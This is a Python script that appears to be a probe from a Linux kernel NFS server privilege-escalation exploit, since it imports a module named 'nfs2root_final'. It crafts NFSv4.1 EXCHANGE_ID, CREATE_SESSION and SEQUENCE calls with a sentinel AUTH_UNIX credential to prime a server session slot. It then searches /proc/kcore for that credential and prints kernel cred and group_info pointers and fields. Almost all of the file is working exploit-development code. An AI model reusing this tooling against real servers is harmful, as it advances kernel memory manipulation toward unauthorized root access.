#!/usr/bin/env python3
"""probe_one.py -- prime one slot with a sentinel cred and inspect it live.

Uses /proc/kcore over the first NG_WIN bytes of the direct map (the kernel
heap lands low), finds the slot by its unique uid, and prints the real
cr_group_info pointer plus the target's usage/ngroups.

usage: sudo python3 probe_one.py [host] [port] [ngids]
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nfs2root_final as F                        # noqa: E402
from kcore import KCore                           # noqa: E402

UID = 0x55667788
WIN = int(os.environ.get("NG_WIN", "0x20000000"), 0)


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    ng = int(sys.argv[3]) if len(sys.argv) > 3 else 14
    gids = [0x33445500 + k for k in range(ng)]
    nf = F.NFS(host, port)
    owner = b"one-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 4)]))
    r = nf.call(F.compound(b"", [F.create_session(clid, 2, F.CACHED, 4)]))
    st, ops = F.walk(r)
    sid = r[ops[0][2]:ops[0][2] + 16]
    F.CRED[0] = (UID, gids, b"one")
    rr = nf.call(F.compound(b"", [F.sequence(sid, 1, 1, 0)]), F.AUTH_UNIX)
    F.CRED[0] = None
    st, ops = F.walk(rr)
    print("[*] prime slot0: status=%s ops=%s (ngids=%d)" % (st, ops[:1], ng))

    kc = KCore()
    segs = [s for s in kc.segs if s[0] < 0xffffa00000000000]
    big = max(segs, key=lambda s: s[1] - s[0])
    lo, hi, off = big
    end = min(hi, lo + WIN)
    marker = struct.pack("<I", UID)
    chunk = 1 << 25
    addr = lo
    while addr < end:
        n = min(chunk, end - addr)
        kc.f.seek(off + (addr - lo))
        try:
            data = kc.f.read(n)
        except OSError:
            addr += n
            continue
        pos = 0
        while True:
            i = data.find(marker, pos)
            if i < 0:
                break
            pos = i + 1
            if i + 24 > len(data):
                continue
            if struct.unpack_from("<I", data, i + 4)[0] != 0:
                continue
            if struct.unpack_from("<I", data, i + 16)[0] != F.AUTH_UNIX:
                continue
            va = addr + i
            ctx = data[max(0, i - 8):i + 56]
            print("[+] cred@%#x slot@%#x" % (va, va - 8))
            print("    %s" % " ".join("%02x" % c for c in ctx))
            gi = struct.unpack_from("<Q", ctx, 16)[0]
            print("    cr_group_info=%#x align64=%s" % (gi, gi % 64 == 0))
            try:
                head = kc.read(gi, 8)
                usage, ngroups = struct.unpack_from("<iI", head, 0)
                print("    -> usage=%d ngroups=%d" % (usage, ngroups))
                if ngroups and ngroups < 32:
                    print("       gids=%s" % (struct.unpack_from(
                        "<%dI" % ngroups, kc.read(gi + 8, 4 * ngroups)),))
            except ValueError as e:
                print("    -> unreadable: %s" % e)
            return 0
        addr += n
    print("[!] uid marker not found in first %#x bytes" % WIN)
    return 3


if __name__ == "__main__":
    sys.exit(main())
